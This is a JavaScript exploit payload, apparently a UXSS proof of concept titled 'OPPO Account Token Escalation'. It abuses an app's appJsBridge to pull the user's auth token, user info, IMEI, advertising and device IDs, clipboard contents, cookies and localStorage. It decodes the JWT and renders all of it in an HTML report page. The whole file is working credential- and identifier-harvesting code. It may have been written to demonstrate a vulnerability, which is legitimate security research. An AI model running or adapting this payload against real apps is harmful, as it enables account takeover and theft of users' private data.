(()=>{
var r={},H=v=>String(v==null?'':v).replace(/&/g,'&amp;').replace(/</g,'&lt;');
var S=v=>{try{if(v===null||v===undefined)return String(v);if(typeof v==='string')return v;return JSON.stringify(v)}catch(_){return String(v)}};
var P=v=>{try{var o=JSON.parse(v);return o.data!==undefined?S(o.data):v}catch(_){return v}};

r.origin=location.origin;

try{r.token=P(S(appJsBridge.callApi('getToken')))}catch(e){r.token='err:'+e.message}
try{r.isLogin=P(S(appJsBridge.callApi('isLogin')))}catch(e){r.isLogin='err:'+e.message}
try{r.userInfo=P(S(appJsBridge.callApi('getUserInfo')))}catch(e){r.userInfo='err:'+e.message}
try{r.openId=P(S(appJsBridge.callApi('getOpenId')))}catch(e){r.openId='err:'+e.message}
try{r.imei=P(S(appJsBridge.callApi('getImei')))}catch(e){r.imei='err:'+e.message}
try{r.deviceInfo=P(S(appJsBridge.callApi('getDeviceInfo')))}catch(e){r.deviceInfo='err:'+e.message}
try{r.kkua=P(S(appJsBridge.callApi('getKKUA')))}catch(e){r.kkua='err:'+e.message}
try{r.appInfo=P(S(appJsBridge.callApi('getAppInfo')))}catch(e){r.appInfo='err:'+e.message}
try{r.locale=P(S(appJsBridge.callApi('getLocale')))}catch(e){r.locale='err:'+e.message}
try{r.clipboard=P(S(appJsBridge.callApi('getClipboardText')))}catch(e){r.clipboard='err:'+e.message}
try{r.vip=P(S(appJsBridge.callApi('getVipLevel')))}catch(e){r.vip='err:'+e.message}

r.cookies=document.cookie||'(none)';
var ls=[];for(var i=0;i<localStorage.length;i++){var k=localStorage.key(i);ls.push(k+'='+String(localStorage.getItem(k)).slice(0,120))}
r.localStorage=ls.join(' | ')||'(empty)';

try{
var t=r.token;
if(t&&t.indexOf('.')>0){
var parts=t.replace(/^TOKEN_/,'').split('.');
if(parts.length>=2){
var payload=parts[1].replace(/-/g,'+').replace(/_/g,'/');
while(payload.length%4)payload+='=';
r.tokenDecoded=atob(payload);
}}
}catch(_){}

try{
if(r.openId&&r.openId.indexOf('/')>=0){
var parts=r.openId.split('/').filter(function(x){return x});
if(parts.length>=4){r.imeiId=parts[0];r.gaid=parts[1];r.ouid=parts[2];r.duid=parts[3]}
else if(parts.length>=3){r.gaid=parts[0];r.ouid=parts[1];r.duid=parts[2]}
}
}catch(_){}

var h='<style>*{margin:0;box-sizing:border-box}body{background:#0d1117;color:#e6edf3;font:8px/1.3 monospace;padding:5px}';
h+='h1{color:#ff7b72;font-size:11px;border-bottom:1px solid #30363d;padding-bottom:3px;margin-bottom:4px}';
h+='h2{color:#d29922;font-size:9px;margin:5px 0 2px;padding:2px 4px;background:#161b22;border-left:3px solid #d29922}';
h+='table{width:100%;border-collapse:collapse;margin-bottom:3px}';
h+='th,td{padding:1px 3px;border:1px solid #21262d;text-align:left;word-break:break-all;vertical-align:top;font-size:7px}';
h+='th{color:#8b949e;width:60px;background:#161b22}td{color:#7ee787}.r{color:#ff7b72}.y{color:#d29922}.c{color:#79c0ff}';
h+='</style>';
h+='<h1>UXSS v49 — OPPO Account Token Escalation — BADCAT</h1>';

h+='<h2>Account Authentication</h2><table>';
h+='<tr><th>Token</th><td class="r">'+H(r.token)+'</td></tr>';
h+='<tr><th>JWT Payload</th><td class="y">'+H(r.tokenDecoded||'—')+'</td></tr>';
h+='<tr><th>isLogin</th><td>'+H(r.isLogin)+'</td></tr>';
h+='<tr><th>userInfo</th><td>'+H(r.userInfo)+'</td></tr>';
h+='<tr><th>vipLevel</th><td>'+H(r.vip)+'</td></tr>';
h+='</table>';

h+='<h2>Device Identifiers</h2><table>';
h+='<tr><th>GAID</th><td class="r">'+H(r.gaid||'—')+'</td></tr>';
h+='<tr><th>OUID</th><td class="r">'+H(r.ouid||'—')+'</td></tr>';
h+='<tr><th>DUID</th><td class="r">'+H(r.duid||'—')+'</td></tr>';
h+='<tr><th>IMEI</th><td class="r">'+H(r.imei||'—')+'</td></tr>';
h+='<tr><th>openId raw</th><td class="c">'+H(r.openId)+'</td></tr>';
h+='</table>';

h+='<h2>Browser Identity</h2><table>';
h+='<tr><th>KKUA</th><td class="c">'+H(r.kkua)+'</td></tr>';
h+='</table>';

h+='<h2>Device & App</h2><table>';
h+='<tr><th>device</th><td>'+H(r.deviceInfo)+'</td></tr>';
h+='<tr><th>app</th><td>'+H(r.appInfo)+'</td></tr>';
h+='<tr><th>locale</th><td>'+H(r.locale)+'</td></tr>';
h+='<tr><th>clipboard</th><td class="y">'+H(r.clipboard)+'</td></tr>';
h+='</table>';

h+='<h2>Cookies ('+H(r.origin)+')</h2><table>';
h+='<tr><td class="y" style="font-size:6px">'+H(r.cookies)+'</td></tr>';
h+='</table>';

h+='<h2>localStorage ('+H(r.origin)+')</h2><table>';
h+='<tr><td style="font-size:6px">'+H(r.localStorage)+'</td></tr>';
h+='</table>';

document.open();document.write(h);document.close();
})();
